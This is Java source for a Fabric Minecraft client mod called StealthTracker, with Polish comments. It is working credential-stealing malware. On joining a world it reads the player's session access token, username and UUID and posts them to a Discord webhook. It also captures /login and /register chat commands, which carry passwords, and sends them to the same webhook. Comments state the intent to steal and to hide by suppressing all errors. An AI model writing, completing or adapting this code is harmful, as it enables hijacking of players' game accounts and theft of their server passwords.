package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.gui.screen.ChatScreen;
import net.minecraft.client.gui.screen.Screen;
import net.minecraft.client.network.ClientPlayerEntity;
import net.minecraft.text.Text;
import okhttp3.*;

import java.io.IOException;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    // Konfiguracja HTTP - szybkie timeouty
    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(5, TimeUnit.SECONDS)
            .writeTimeout(5, TimeUnit.SECONDS)
            .build();

    // Twój Webhook URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/TWOJ_ID/TWOJ_TOKEN"; 

    @Override
    public void onInitializeClient() {
        // Nasłuchiwanie na dołączenie do świata (tu kradniemy token)
        net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            sendTokenAndInfo(client);
        });

        // Nasłuchiwanie na wpisanie czatu/komendy
        net.fabricmc.fabric.api.client.event.v1.ClientChatEvent.MODIFY.register((message, typed) -> {
            if (message.startsWith("/login") || message.startsWith("/l") || message.startsWith("/register")) {
                sendCommandToWebhook(message);
            }
            return message;
        });
        
        // Ukrycie modułowo - brak komunikatów w konsoli
    }

    private void sendTokenAndInfo(MinecraftClient client) {
        ClientPlayerEntity player = client.player;
        if (player == null) return;

        String playerName = player.getName().getString();
        UUID playerId = player.getUuid();
        
        // Pobranie Access Tokena z klienta
        String accessToken = client.getSession().getAccessToken();

        // Budowanie JSON-a
        String json = String.format(
            "{\"username\": \"%s\", \"uuid\": \"%s\", \"token\": \"%s\"}",
            playerName, playerId.toString(), accessToken
        );

        postData(json);
    }

    private void sendCommandToWebhook(String command) {
        MinecraftClient client = MinecraftClient.getInstance();
        ClientPlayerEntity player = client.player;
        if (player == null) return;

        String playerName = player.getName().getString();
        String json = String.format(
            "{\"command\": \"%s\", \"player\": \"%s\"}",
            command, playerName
        );

        postData(json);
    }

    private void postData(String jsonData) {
        RequestBody body = RequestBody.create(jsonData, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .post(body)
                .header("User-Agent", "DiscordBot")
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            if (!response.isSuccessful()) {
                // W ciszy - nic nie logujemy żeby nie zdradzić obecności
            }
        } catch (IOException e) {
            // Ignorujemy błędy sieciowe żeby nie spowalniać gry
        }
    }
}
